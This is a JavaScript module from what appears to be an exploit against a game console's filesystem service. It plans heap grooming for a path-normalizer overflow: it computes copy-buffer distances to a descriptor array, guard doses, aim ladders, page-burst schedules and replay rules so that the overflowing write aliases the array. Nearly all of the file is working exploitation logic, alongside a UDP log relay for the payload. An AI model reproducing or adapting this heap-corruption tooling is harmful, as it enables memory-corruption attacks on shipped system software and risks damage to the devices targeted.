// Start with the detailed wave summaries on, because every measurement run needs the
// state lines and forgetting to toggle them with controller Y loses the run. Controller Y
// still toggles them at runtime.
export const VERBOSE_LOGGING = false;

/*
 * Stream the payload's log to `npm run relay` on the PC. The relay is UDP fire-and-forget: if
 * the receiver is absent the payload carries on. `LOG_RELAY_HOST` is the dotted-quad of the
 * PC, and empty disables the relay. `--relay <pc-ip>` on send or persist bakes that address
 * into the payload, so this constant is only the fallback for a hand-built bundle. The port
 * has to match the receiver's.
 */
export const LOG_RELAY_HOST = "";
export const LOG_RELAY_PORT = 9027;

/*
 * The trigger delay the calibrated build runs with, in nanoseconds. It is the fallback when
 * the schedule is empty and the value the schedule ships armed with, so the two cannot drift.
 * Settled at zero: 400 us bought no extra alias, and 2000 us was rejected by `no-abort` on
 * every timed arm because the guards had finished before the trigger ran.
 */
export const DEFAULT_TRIGGER_DELAY_NS = 0;

/**
 * Cache floors for one attempt: the schedule entry, or the two constants when it is empty.
 * Pure on purpose: callers pass the fallbacks explicitly, so resolving twice on the same
 * object cannot return the value the first call wrote.
 */
export function resolveCacheFloors(schedule, attemptNumber, windowFallback, fieldFallback,
                                   clampLast = false) {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return {window: windowFallback, field: fieldFallback};
    }

    const attempt = Math.max(1, attemptNumber || 1);
    let index = (attempt - 1) % entries.length;

    /* An escalating schedule keeps its last entry instead of cycling back to the cheap arm. */
    if (clampLast && attempt > entries.length) {
        index = entries.length - 1;
    }

    const entry = entries[index] || [];

    return {
        window: Number.isFinite(entry[0]) ? entry[0] : windowFallback,
        field: Number.isFinite(entry[1]) ? entry[1] : fieldFallback
    };
}

/**
 * The pin-phase arm for one attempt: base, no-dirty, no-bottleneck or neither.
 *
 * Pure on purpose: the schedule is a bench knob, and resolving it twice on the same object
 * cannot return the value the first call wrote. Unknown entries fall back to `base`.
 */
export function resolvePinPhase(schedule, attemptNumber, fallback = "base") {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return fallback;
    }

    const attempt = Math.max(1, attemptNumber || 1);
    const entry = entries[(attempt - 1) % entries.length];
    const known = ["base", "no-dirty", "no-bottleneck", "neither", "mini"];

    return known.includes(entry) ? entry : fallback;
}

/**
 * The path-slot arm for one attempt: `base` launches the four path slots, `dynamic` only
 * the slots that carry a real piece.
 *
 * Pure on purpose: the schedule is a bench knob, and resolving it twice on the same object
 * cannot return the value the first call wrote. Unknown entries fall back to `base`.
 */
export function resolvePathSparePhase(schedule, attemptNumber, fallback = "base") {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return fallback;
    }

    const attempt = Math.max(1, attemptNumber || 1);
    const entry = entries[(attempt - 1) % entries.length];
    const known = ["base", "dynamic"];

    return known.includes(entry) ? entry : fallback;
}

/**
 * Trigger delay for one attempt: the schedule entry, or the fallback when it is empty.
 *
 * Entries are nanoseconds, the unit `SLEEP` takes and the one `roleDelays` already uses.
 * The schedule cycles, unlike the cache floors: the ordering experiment compares arms from
 * the same session, so every attempt has to land on the next arm rather than stay on the
 * last one.
 */
export function resolveTriggerDelay(schedule, attemptNumber, fallback) {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return fallback;
    }

    const attempt = Math.max(1, attemptNumber || 1);
    const candidate = entries[(attempt - 1) % entries.length];

    return Number.isSafeInteger(candidate) && candidate >= 0 ? candidate : fallback;
}

/**
 * How many class-2 pages the copy wave holds on this attempt.
 *
 * Per attempt, like the other schedules here. An empty schedule disarms the burst entirely,
 * which is production. An entry that is not a positive integer reads as 0 rather than falling
 * back to a default: the number decides how many pages are charged, and a silent fallback would
 * move the geometry while the log line still named the armed value.
 *
 * The caller charges or releases the difference (`alignClassPageBursts`), so the schedule says
 * how many pages are held during the copy phase of that attempt, not how many to open.
 */
export function resolveBurstPages(schedule, attemptNumber = 1) {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return 0;
    }

    const attempt = Math.max(1, attemptNumber || 1);
    const candidate = entries[(attempt - 1) % entries.length];

    return Number.isSafeInteger(candidate) && candidate > 0 ? candidate : 0;
}

/**
 * The aim, derived from the pin cost. Kept as a fallback, not as a model.
 *
 * The sum 0x1B30 + 0x800 + 0x10 reproduces the calibrated 0x2340, and that is why it ships: it
 * has never produced another value on this build. It is not causal. The decrypted module shows
 * the distance between the copy buffer and the descriptor array is a page-level gap inside the
 * class allocator (`d = N*0x1000 + k*0x600 - c*0x330`), while the pin cost is a sum of chunk
 * bytes and the payload piece is a message size. Both decompose to 0x2340 by coincidence.
 * The wave will derive its aim from the guard dose instead; until that ships, this stays
 * because removing it would drop the only derivation in place.
 *
 * Returns null when either term is unusable, so the caller keeps the configured constant.
 */
export function deriveMarkerOffset(pinCost, slotSize) {
    if (!Number.isSafeInteger(pinCost) || pinCost <= 0) {
        return null;
    }

    if (!Number.isSafeInteger(slotSize) || slotSize <= 0) {
        return null;
    }

    return pinCost + slotSize + 0x10;
}

/*
 * The copy-buffer geometry of one wave, from the decrypted 23.0.1 module.
 *
 * The buffer is the 0x301 scratch of the path normalizer, so class 42: one page per slab and
 * five chunks of 0x330. The descriptor array is 0x5A0, class 51: 0x600 per chunk. Both come
 * from the same class allocator, whose page heap hands out a free run from its bottom up, so
 * every class-42 slab the wave holds before the trigger moves the buffer one page up. The two
 * distances measured on this build (0x2340 and 0x1340) both reproduce this law.
 */
export const COPY_CHUNK_BYTES = 0x330;
export const COPY_CHUNKS_PER_SLAB = 5;
export const PAGE_BYTES = 0x1000;

/*
 * The descriptor array is a 0x5A0 class-51 object: one 0x600 chunk of the same page heap,
 * ten entries of 0x90, three 0x30 ways per entry. A copy step writes 0x42 filler from the
 * buffer up to the marker and the 18-byte header at the marker, so the only question a
 * shot asks is whether that write interval reaches the array (T78.7, T78.8).
 */
export const ARRAY_CHUNK_BYTES = 0x600;
export const ARRAY_BYTES = 0x5A0;
export const HEADER_BYTES = 0x12;

/**
 * Where one copy step's write lands relative to the descriptor array.
 *
 * `distance` is the measured geometry (array address minus buffer address, from
 * `predictMarkerOffset`); `aim` is the marker offset the wave arms. The write covers
 * `[buffer, buffer + aim + header)`, so it is either entirely below the array, exactly on
 * its first header bytes, or it drags filler across it. A non-positive distance means the
 * buffer did not land below the array at all: the copy then moves away from it, which the
 * caller must treat as a miss, never as a hit.
 */
export function classifyShot({distance, aim, headerBytes = HEADER_BYTES}) {
    if (!Number.isSafeInteger(distance) || distance <= 0) {
        return "away";
    }

    if (!Number.isSafeInteger(aim) || aim <= 0) {
        return "invalid";
    }

    if (aim === distance) {
        return "hit";
    }

    return aim + headerBytes <= distance ? "short" : "cross";
}

/**
 * Whether a dose can only fill whole pages of the run it lands in.
 *
 * The run below the array is the region the group release creates, and a dose is safe when
 * it carves **one page fewer than the run holds**: the buffer then takes a chunk of the
 * run's last page, so the distance is `0x1000 - chunkIndex * 0x330` whatever the run size
 * is, a larger run only pushes the aim short, and a smaller one cannot hold the dose at all
 * and sends the buffer outside the run. A dose that carves the whole run, or more, leaves
 * the buffer in a page the model does not place, which is why every measured aim above the
 * floor is a bet on the run size.
 */
export function isSafeDose({runPages, guardChunks}) {
    if (!Number.isSafeInteger(runPages) || runPages <= 0 ||
        !Number.isSafeInteger(guardChunks) || guardChunks < 0) {
        return false;
    }

    return Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB) === runPages - 1;
}

/**
 * The marker offset a wave must arm for a given dose, or 0 when the dose cannot fit.
 *
 * `runPages` is the number of free pages in the run below the descriptor array; `guardChunks`
 * is the number of class-42 chunks live when the trigger allocates. Returns the distance from
 * the trigger's buffer to the start of the array, which is exactly the offset the 18-byte
 * header has to land on, and 0 when the slabs the dose needs would leave the run.
 */
export function predictMarkerOffset({runPages, guardChunks, arrayChunk = 0,
    pageBytes = PAGE_BYTES, chunkBytes = COPY_CHUNK_BYTES,
    arrayChunkBytes = ARRAY_CHUNK_BYTES}) {
    if (!Number.isSafeInteger(runPages) || runPages <= 0) {
        return 0;
    }

    if (!Number.isSafeInteger(guardChunks) || guardChunks < 0) {
        return 0;
    }

    if (!Number.isSafeInteger(arrayChunk) || arrayChunk < 0) {
        return 0;
    }

    const perSlab = Math.floor(pageBytes / chunkBytes);
    const carvedPages = Math.floor(guardChunks / perSlab);
    const chunkIndex = guardChunks % perSlab;
    const distance = (runPages - carvedPages) * pageBytes + arrayChunk * arrayChunkBytes -
        chunkIndex * chunkBytes;

    return distance > 0 ? distance : 0;
}

/*
 * Run sizes the calibrated wave has been measured in: two pages twice, three pages seventeen
 * times, four pages once, over twenty attempts across two runs of ten. The wave cannot read its
 * run size, so a plan may only reason about sizes it has seen and must treat every other
 * reachable size as possible.
 */
export const OBSERVED_RUN_PAGES = [2, 3, 4];

/**
 * Whether a dose aimed at one run stays a harmless miss on every other run the wave reaches.
 *
 * `isSafeDose` only answers "does this dose carve one page fewer than its own run", which is the
 * rung's premise and nothing more. The hole that leaves is real and was measured: a ten-chunk
 * dose aimed at a three-page run carves two pages, so on a two-page run it carves the whole run
 * and the buffer no longer sits below the array at all. The aim then lands past the array and
 * the shot crosses it — a harmless miss is exactly what does *not* happen.
 *
 * A run a dose over-carves, a run whose distance is shorter than the aim, and a run whose slabs
 * leave the free block all disqualify the rung: the plan bets on the run size, so it may not
 * ship a dose that only works for one of them.
 */
export function isShotSafeAcrossRuns({aim, guardChunks, targetRunPages,
    runPageList = OBSERVED_RUN_PAGES, headerBytes = HEADER_BYTES}) {
    if (!Number.isSafeInteger(aim) || aim <= 0) {
        return {ok: false, reason: "no-aim", crossed: []};
    }

    const perSlab = Math.floor(PAGE_BYTES / COPY_CHUNK_BYTES);
    const carvedPages = Math.floor(guardChunks / perSlab);
    const crossed = [];

    for (const runPages of runPageList) {
        if (runPages === targetRunPages) {
            continue;
        }

        if (carvedPages >= runPages) {
            crossed.push(runPages);
            continue;
        }

        const distance = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (distance <= 0 || aim + headerBytes > distance) {
            crossed.push(runPages);
        }
    }

    if (crossed.length) {
        return {ok: false, reason: "crosses-run", crossed};
    }

    return {ok: true, reason: null, crossed: []};
}

/**
 * Every (guard count, aim) pair that can hit a run of `runPages` pages, smallest aim first.
 *
 * The payload cannot observe the run length, so it ships a list of these and lets the readback
 * say which one hit. A pair only reaches the run when the slabs it carves fit under the array;
 * an unreachable pair would land its buffer in another free block, so it is left out rather
 * than guessed at.
 */
export function planGuardLadder({runPages, maxGuards = 16}) {
    const rungs = [];

    for (let guardCount = 1; guardCount <= maxGuards; guardCount++) {
        const guardChunks = guardCount * 2;
        const aim = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (aim === 0) {
            continue;
        }

        rungs.push({runPages: runPages, guardCount: guardCount, guardChunks: guardChunks,
            carvedPages: Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB), aim: aim});
    }

    rungs.sort((left, right) => left.aim - right.aim);
    return rungs;
}

/**
 * The safe shot for every run size the wave can reach, most likely run first.
 *
 * A rung is a dose whose page count is one below the run it targets (`isSafeDose`), so its
 * aim is the shortest one that dose can produce and every other run size turns the shot
 * into a harmless miss. Among the doses that fit one run, the largest one wins: it leaves
 * the buffer highest in the run, which is the shortest blind write.
 *
 * `unreachable` names the run sizes no launchable dose can shoot safely. That list is the
 * measurement, not a failure: with four rename slots a three-page run has no safe shot, so
 * the wave either changes its composition or keeps betting on the run size.
 */
export function planSafeShots({maxRunPages = 4, maxGuards = 4, preference = null} = {}) {
    const order = Array.isArray(preference) && preference.length
        ? preference : [3, 2, 4, 1].filter(run => run <= maxRunPages);
    const crossRunList = OBSERVED_RUN_PAGES.filter(run => run <= maxRunPages);
    const best = new Map();

    for (let guardCount = 1; guardCount <= maxGuards; guardCount++) {
        const guardChunks = guardCount * 2;
        const runPages = Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB) + 1;

        if (runPages > maxRunPages || !isSafeDose({runPages: runPages, guardChunks: guardChunks})) {
            continue;
        }

        const aim = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (!aim) {
            continue;
        }

        if (!isShotSafeAcrossRuns({aim: aim, guardChunks: guardChunks,
            targetRunPages: runPages, runPageList: crossRunList}).ok) {
            continue;
        }

        const previous = best.get(runPages);

        if (previous && previous.aim <= aim) {
            continue;
        }

        best.set(runPages, {runPages: runPages, guardCount: guardCount, guardChunks: guardChunks,
            carvedPages: Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB),
            chunkIndex: guardChunks % COPY_CHUNKS_PER_SLAB, aim: aim});
    }

    const shots = [];
    const unreachable = [];

    for (const runPages of order) {
        const shot = best.get(runPages);

        if (shot) {
            shots.push(shot);
        } else {
            unreachable.push(runPages);
        }
    }

    return {shots: shots, unreachable: unreachable};
}

/*
 * The ladder's dose: all four rename slots, eight class-42 chunks.
 *
 * A smaller dose would carve less, but the wave needs those four slots to keep the gates it
 * reads (the trigger waits on slot 11 and the receive-margin gate reads guard1's span), so the
 * dose is whatever the composition can launch. Eight chunks also happens to be the dose whose
 * one-page case lands *past* the array: d(1) = -0x990, which is 0x3F0 bytes beyond the ten
 * descriptors. A six-chunk dose does not have that property: d(1) = -0x330 puts the buffer
 * inside the array, where the copy damages it while the readback reports a clean miss.
 */
var LADDER_GUARD_COUNT = 4;
/*
 * The ladder stops at the two-page run, so its last rung is 0x1670.
 *
 * The four-page rung (0x2670) used to be the third step and is now off: it has never aliased on
 * this console, and it is the only rung whose crossing against a one-page geometry lands at a
 * way's `+0x20`, the block pointer and length. A rung that cannot hit can only spend attempts to
 * reach the one departure that can send arbitrary memory to the NAND, which is not a trade this
 * bench needs. Nothing else changes: `planAimLadder` still derives a rung for any run size it is
 * asked about, the plan just no longer asks for that one.
 */
var LADDER_MAX_RUN_PAGES = 3;
var LADDER_ATTEMPT_LIMIT = 4;
/*
 * Which rung the first attempt of a run fires.
 *
 * The ladder ships ascending, so rung 0 is the shortest aim it can produce (0x670 at eight
 * chunks) and rung 1 is the calibrated one (0x1670). A run that starts at rung 1 spends no
 * attempt on the short aim, which is why 0x670 had only ever been fired by the probe path.
 *
 * Armed at 0 for the N=2 bench (llm/SAFE-AIM-N2-LEAD.md): three attempts prove whether the
 * run below the array is two pages, then the single climb to 0x1670 is the witness that the
 * chain still places its buffer where it always did. Revert to 1 before a run meant to hit at
 * the calibrated aim, or the first three attempts buy a shot that build does not serve.
 */
var LADDER_START_RUNG = 0;
/*
 * Shorts a rung must read before the ladder climbs. Two is the measured minimum: one transient
 * `N=4` attempt was enough to make a one-short proof wrong (run 7, attempt 7 crossed).
 *
 * Six for the burst sweep, one per entry: the aim must not advance while a burst entry is still
 * to be fired. The pairs that matter are `(B, 0x670)`, which hits at `Z = B+2`, and `(B, 0x1670)`,
 * which hits at `Z = B+3` and crosses at `Z = B+2`. A climb after five shorts would hand `0x1670`
 * to the sixth attempt, i.e. to `B = 5`, where a proven seven-page run is exactly the crossing
 * case. Six confirmations also mean the climb lands past the production budget, so the sweep
 * fights with one aim and no witness (`BURST_PAGE_SCHEDULE`).
 */
var LADDER_CONFIRM_SHORTS = 6;
/*
 * Hold the rung once a hit has been read, even after a short. The hit proves the run size; a
 * later short at the same aim means the layout moved or the attempt was unlucky, and the next
 * rung would be a cross on the proven run. Holding keeps the retry on the proven aim instead.
 * The cost is a stall if the run truly grew: the tested build is three pages, so the retry
 * stays on 0x1670. The ladder still climbs on a short when no rung has hit.
 */
var LADDER_HOLD_AFTER_HIT = true;
/*
 * Stop the run on the readback that proves the rung, instead of spending the remaining attempts
 * on the same aim again.
 *
 * Armed for the N=2 bench: a hit at 0x670 answers the question the bench asks, and the attempts
 * left were reserved for the 0x1670 witness. Production never reads it, because a hit promotes
 * and the attempt loop has already returned on `permissionProven` by then.
 *
 * A hit only counts as an answer when the attempt stopped before the address stage. A full-chain
 * hit whose address stage ran and failed is replayed instead (`HIT_REPLAY_ATTEMPTS`): the miss
 * is downstream of the proof the hit gave, so stopping there would discard it.
 */
var LADDER_STOP_AFTER_HIT = true;
/*
 * Attempts that replay the configuration whose shot just aliased, when the address stage that
 * follows it did not qualify a plan.
 *
 * An `aliased` readback proves the shot put its buffer at the array's distance. The address
 * copies then run on the same heap through the same pages (`ALIAS-46` holds the burst for
 * exactly that reason), so a failure there is downstream of the proof: it says discovery
 * missed, not that the rung or the burst was wrong. Moving to the next schedule entry would
 * throw the proof away and spend the boot on a geometry that has never aliased; replaying it
 * costs one attempt per sample and keeps the proven one.
 *
 * Two is the floor the operator asked for, and the corpus supports it: at a fixed burst, one
 * boot aliased on five consecutive attempts (`logs/20261213-165407-335Z.log`, attempts 2 to 6
 * at burst=1), another aliased on four then missed five (`logs/20261213-170902-309Z.log`). A
 * repeat is not an independent sample -- the first hit already pointed a descriptor at the
 * prime -- so two replays buy a second and third read, not a fresh experiment.
 *
 * One quota per run: after it, the sweep resumes, and a later hit at another configuration
 * continues normally. That bound is what keeps a boot whose address stage never qualifies
 * from replaying forever.
 *
 * Zero disarms the replay: a hit then moves to the next schedule entry like any other verdict.
 */
var HIT_REPLAY_ATTEMPTS = 2;
/*
 * Re-sweeps the release search may spend when the first sweep found no candidates at all.
 *
 * The measured blind case (ALIAS-48) is a hit whose 2 MiB window holds no live FS structure:
 * closing every neighbour changes nothing, and the run ends with the alias still proven. A
 * re-sweep opens a fresh neighbourhood and releases it again -- one second, no wave. Its
 * yield is expected to be low, because between the two sweeps only our IPC moves fsp-srv's
 * heap, so the second batch is mostly served the first batch's freed blocks (LIFO free
 * lists) and lands outside the window again. The value is the log line: it says whether
 * that recycling is real, which no counter can show.
 *
 * The gate is the post-sweep alias probe: the re-sweep only runs when the entry still reads
 * aliased, so a run whose alias died falls straight to the replay decision. Zero disarms it.
 */
var BLIND_RESWEEP_ATTEMPTS = 1;
/*
 * Class-2 pages held while the copy wave runs, one entry per attempt, resolved per attempt into
 * `CLASS_PAGE_BURST_PAGES`.
 *
 * This is the N=2 lever (llm/SAFE-AIM-N2-LEAD.md). The copy buffer sits in the free run below
 * the descriptor array, so the aim is a function of how many pages that run holds: the aim
 * 0x670 needs two, and a class-2 page taken out of the run shortens it by exactly one (128
 * cmd-400 objects charge one page, ALLOC-12 and ALLOC-11).
 *
 * The run size is not a build constant and has no client counter, so the schedule is a search,
 * and it starts at zero: a boot that is already two pages needs no page of the heap, so the
 * cheapest answer is tried before anything is charged.
 *
 *   0  Z = 2   the plain shot, no burst at all: nothing charged, nothing risked
 *   1  Z = 3   one page held, the dominant boot on this build (17 of 20 attempts)
 *   2  Z = 4   the next size up, and the case most other heaps will be
 *   3  Z = 5   a boot carrying one page of fragment on top of a three-page run
 *   4  Z = 6   one more page of fragment
 *   5  Z = 7   the widest run the attempt budget reaches; safe to fire because the short at
 *              entry 4 has already proven Z >= 7, and a hit here is the only way that run is
 *              ever covered (`d = 0x670` at five pages held)
 *
 * Every entry fights with the same aim, 0x670. The calibrated 0x1670 that used to close the
 * schedule as a witness is gone from production, and it is not a loss: a run that reads six full
 * shorts has proven Z >= 8, so the witness could only ever fire on a run it cannot reach, and its
 * own pair (B, 0x1670) crosses a run of B+2 pages. The rung still exists for benches that have
 * more attempts than entries.
 *
 * Each entry is paid for by the short before it: a full short fired with the full dose proves the
 * run has one page more than the entry assumed, so the next page is earned and the sweep stops on
 * the attempt budget rather than on a geometry. The hit lands at B = Z - 2 and the over-carve at
 * B = Z - 1, so a page charged past a hit is the one entry that writes above the array, where
 * neither the readback nor the canary can see it. That is the rule the attempt loop enforces, not
 * the schedule (`planNextAttemptConfig`): climb on a full short, with a full dose, never after a hit.
 *
 * Empty disarms the feature.
 */
var BURST_PAGE_SCHEDULE = [0, 1, 2, 3, 4, 5];

/**
 * How many consecutive proven shorts a rung needs before the ladder may climb.
 *
 * The proof a rung rests on is one attempt old, and the measured layout drifts between attempts:
 * run 7 saw `N=4` for a single attempt, and the climb that short triggered fired `0x2670` into a
 * layout that had already returned to `N=3`, which crossed the array. Requiring the same rung to
 * read short twice filters exactly that, so a transient excursion costs an attempt instead of an
 * array, and a real move costs one extra attempt before the climb.
 */
export function nextShotStreak({shorts = 0, verdict, needed = 1}) {
    if (verdict !== "short") {
        return {shorts: 0, confirmed: false};
    }

    const next = Math.max(0, Number(shorts) | 0) + 1;
    const target = Math.max(1, Number(needed) | 0);

    return {shorts: next, confirmed: next >= target};
}

/**
 * The aim ladder: one rung per run size, ascending, each fired only after the previous rung's
 * readback proved the write stopped below the array.
 *
 * Rung `k` targets run `k`, so its aim is that run's distance. Firing them in ascending order is
 * what makes each one safe: a total miss at `aim(k-1)` means the distance is larger than that
 * aim, which leaves run `k` as the smallest run still possible, and `aim(k)` is that run's own
 * distance. Nothing is assumed but the measured law, so a wrong guess costs a short write
 * instead of a crossing.
 *
 * A run whose distance is not positive is skipped, not guessed at: the one-page run puts the
 * buffer past the array at eight chunks, where it can neither be hit nor damaged.
 */
export function planAimLadder({guardCount = LADDER_GUARD_COUNT,
    maxRunPages = LADDER_MAX_RUN_PAGES} = {}) {
    const guards = Math.max(0, Number(guardCount) | 0);
    const guardChunks = guards * 2;
    const shots = [];

    for (let runPages = 1; runPages <= maxRunPages; runPages++) {
        const aim = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (aim > 0) {
            shots.push({runPages: runPages, guardCount: guards, guardChunks: guardChunks,
                carvedPages: Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB),
                chunkIndex: guardChunks % COPY_CHUNKS_PER_SLAB, aim: aim});
        }
    }

    return shots;
}

/**
 * How many 0x800 messages one path has to span for a given aim.
 *
 * The marker and its header have to fit in the last piece, and the path has to be split
 * over at least two messages: the normalizer bug only fires on a multi-buffer path, so a
 * path that fits in one message never reaches the copy at all.
 */
export function payloadBytesForAim(aim, slotSize = 0x800, minimumPieces = 2) {
    if (!Number.isSafeInteger(aim) || aim <= 0) {
        return 0;
    }

    const required = aim + HEADER_BYTES + 1;
    const pieces = Math.max(minimumPieces, Math.ceil(required / slotSize));

    return pieces * slotSize;
}

/**
 * What the dose actually held when the copy started.
 *
 * A guard owns two 0x330 chunks only while its rename handler runs, so the dose is the number
 * of guards still in flight at the trigger's start. `roleTimings` measures each role's send
 * span against the trigger's start: a guard that starts after it never queued its rename, and
 * a guard that ends before it had already freed its chunks. Both under-deliver the aim without
 * failing any other gate, which is how a ten-chunk wave fired a ten-chunk aim with eight.
 */
export function describeDose({roleTimings, guardLabels, chunksPerGuard = 2}) {
    const labels = Array.isArray(guardLabels) ? guardLabels : [];
    const live = [];
    const late = [];
    const gone = [];
    const unknown = [];

    for (const label of labels) {
        const timing = roleTimings ? roleTimings[label] : null;

        if (!timing || !Number.isFinite(timing.relStartUs) || !Number.isFinite(timing.relEndUs)) {
            unknown.push({label, atUs: null});
            continue;
        }

        /*
         * The same boundary the `shape` gate uses: a guard is live when its send started
         * strictly before the trigger and had not returned. Equal ticks count as late, so the
         * log and the gate can never disagree about the same wave.
         */
        if (timing.relStartUs >= 0) {
            late.push({label, atUs: timing.relStartUs});
        } else if (timing.relEndUs <= 0) {
            gone.push({label, atUs: timing.relEndUs});
        } else {
            live.push(label);
        }
    }

    return {
        guardCount: labels.length,
        liveCount: live.length,
        chunks: live.length * chunksPerGuard,
        expectedChunks: labels.length * chunksPerGuard,
        live, late, gone, unknown
    };
}

/**
 * The slot plan for one safe shot: which roles carry path pieces, which carry a spare
 * one-byte descriptor, and which carry a rename.
 *
 * Guards come from the four rename-capable slots first, then from the path slots the
 * shorter payload no longer needs. The order of `guardRoles` is the priority order, so the
 * borrowed slots (which sit earlier in `workerRoles`) come first and get the shortest
 * delays. Returns null when the aim needs more path slots than exist or the dose needs more
 * rename slots than this composition can free.
 */
export function planShotComposition({guardCount, aim, pathSlots = [2, 3, 4, 5],
    renameSlots = [7, 8, 10, 11], slotSize = 0x800}) {
    const payloadBytes = payloadBytesForAim(aim, slotSize);

    if (!Number.isSafeInteger(guardCount) || guardCount <= 0 || !payloadBytes) {
        return null;
    }

    /*
     * Every rung launches the four rename slots, so the trigger always waits on slot 11 and the
     * receive-margin gate always has a guard1 span to measure. A dose below that count cannot
     * be launched without changing what the gates read, so it is refused here.
     */
    if (guardCount < renameSlots.length) {
        return null;
    }

    const pieces = payloadBytes / slotSize;
    const fragmentCount = pieces - 1;

    if (fragmentCount > pathSlots.length) {
        return null;
    }

    const free = pathSlots.slice(fragmentCount);
    const borrowed = Math.max(0, guardCount - renameSlots.length);

    if (borrowed > free.length) {
        return null;
    }

    const fragmentRoles = pathSlots.slice(0, fragmentCount);
    const borrowedRoles = free.slice(0, borrowed);
    const spareRoles = free.slice(borrowed);
    const guardRoles = borrowedRoles.concat(renameSlots);
    return {payloadBytes: payloadBytes, fragmentRoles: fragmentRoles,
        spareRoles: spareRoles, guardRoles: guardRoles, pieces: pieces};
}

/**
 * What one readback proves about the shot that just ran.
 *
 * `hit` is the alias. `short` is the only miss the plan may climb from: no primed
 * descriptor moved, so the write stopped below the array, which is the proof that the run
 * is at least the one the rung targeted. `cross` and `unreadable` both end the run: the
 * first wrote filler into the array, and the second cannot tell.
 */
export function classifyShotVerdict(readback) {
    const state = readback?.state;
    const miss = readback?.miss;

    if (state === "aliased") {
        return "hit";
    }

    if (state === "original" && miss === "total") {
        return "short";
    }

    if (state === "original" || state === "displaced") {
        return "cross";
    }

    return "unreadable";
}

/**
 * The next action for a shot plan after one readback.
 *
 * Only `short` advances: it is the one verdict that proves the array is intact and the aim
 * was below the distance. `hit` is done and `cross` or `unreadable` stop the session, so no
 * plan can fire a longer aim after a shot that may already have entered the array.
 */
export function advanceShotPlan({shots, index, verdict}) {
    const current = Array.isArray(shots) && Number.isInteger(index) ? shots[index] : null;

    if (!current) {
        return {action: "stop", index: index, reason: "shot-plan-exhausted"};
    }

    if (verdict === "hit") {
        return {action: "done", index: index, shot: current};
    }

    if (verdict !== "short") {
        return {action: "abort", index: index, shot: current, reason: verdict};
    }

    if (index + 1 >= shots.length) {
        return {action: "stop", index: index, shot: current, reason: "no-safe-rung-left"};
    }

    return {action: "advance", index: index + 1, shot: shots[index + 1]};
}

/**
 * The per-attempt schedule index the next attempt reads, and the replays still owed at it.
 *
 * A configuration is the tuple every per-attempt schedule resolves for one index: the burst
 * size, the pin arm, the cache floors, the marker, the warm-up. The attempt number and that
 * index are the same thing until an attempt holds it, which is when the next attempt has to
 * fire the same tuple again.
 *
 * Only a full short advances. Two verdicts hold the index instead:
 *
 * - **a hit**, because the hit lands when the run is exactly the dose: the burst count is the
 *   distance to the over-carve, so the next entry would leave one page for a two-page dose and
 *   write above the array. The configuration that aliased is the one to replay, never to pass.
 * - **anything else** (`unreadable`, `cross`, a short whose copy stopped before its last step,
 *   or a short no wave carried the full dose on), because one held page is a bet on the run size
 *   and only a proof pays for it. The dose clause is the one that matters most: under-delivery
 *   places the buffer farther from the array, so a short fired with three live guards says the
 *   run is big when it only says the dose was small.
 *
 * `replaysLeft` counts the attempts still owed at `configAttempt`, and it is bookkeeping only:
 * the hit holds the index whether or not a replay is owed. When the hit is the one whose address
 * stage failed, the first hold arms `replayLimit` replays; `armed` tells the caller to log it and
 * to grow its attempt budget.
 *
 * Pure: the loop owns the state, so the off-by-one lives here and the host tests replay it.
 */
export function planNextAttemptConfig({configAttempt = 1, replaysLeft = 0,
    hitNeedsReplay = false, replayLimit = 0, verdict = null, copyComplete = true,
    doseProof = true} = {}) {
    const current = Math.max(1, Number(configAttempt) | 0);

    if (verdict === "hit") {
        const owed = Math.max(0, Number(replaysLeft) | 0);

        if (owed > 0) {
            return {configAttempt: current, replaysLeft: owed - 1, armed: false};
        }

        if (hitNeedsReplay === true && Number(replayLimit) > 0) {
            return {configAttempt: current, replaysLeft: Number(replayLimit) | 0, armed: true};
        }

        return {configAttempt: current, replaysLeft: 0, armed: false};
    }

    if (verdict === "short" && copyComplete === true && doseProof === true) {
        return {configAttempt: current + 1, replaysLeft: 0, armed: false};
    }

    return {configAttempt: current, replaysLeft: 0, armed: false};
}

/**
 * Check that the guard list is one the wave can actually launch.
 *
 * The list drives three things at once: which packets carry a rename, which roles wait on the
 * group-release gate, and which one signals the trigger. A role outside the rename slots would
 * lose its own packet, a guard outside `workerRoles` would never run, and a delay list of the
 * wrong length would leave a guard without a delay. Returns `{ok: true}` or
 * `{ok: false, error: "..."}`, so the packet builder can fail the setup step instead of
 * shipping a wave that cannot place its buffer.
 */
export function validateGuardPlan({guardRoles, guardDelays, workerRoles,
    candidateReadInWave, candidateReadRole, fragmentRoles = [2, 3, 4, 5]}) {
    /*
     * A rename slot is any slot whose packet the guard loop owns at build time: the two
     * filler slots, the two guard slots, and whatever path slots the shorter payload frees
     * (configurePayload only writes the roles it is given, so a freed slot keeps its rename).
     */
    const renameSlots = [2, 3, 4, 5, 7, 8, 10, 11];

    if (!Array.isArray(guardRoles) || !guardRoles.length) {
        return {ok: false, error: "guard-roles-empty"};
    }

    if (Array.isArray(fragmentRoles)) {
        for (const role of guardRoles) {
            if (fragmentRoles.indexOf(role) >= 0) {
                return {ok: false, error: "guard-role-owns-path-piece:" + String(role)};
            }
        }
    }

    if (!Array.isArray(guardDelays) || guardDelays.length !== guardRoles.length) {
        return {ok: false, error: "guard-delays-length"};
    }

    if (new Set(guardRoles).size !== guardRoles.length) {
        return {ok: false, error: "guard-role-duplicate"};
    }

    for (let k = 0; k < guardRoles.length; k++) {
        const role = guardRoles[k];

        if (!Number.isInteger(role) || renameSlots.indexOf(role) < 0) {
            return {ok: false, error: "guard-role-not-a-rename-slot:" + String(role)};
        }

        if (!Array.isArray(workerRoles) || workerRoles.indexOf(role) < 0) {
            return {ok: false, error: "guard-role-not-launched:" + String(role)};
        }

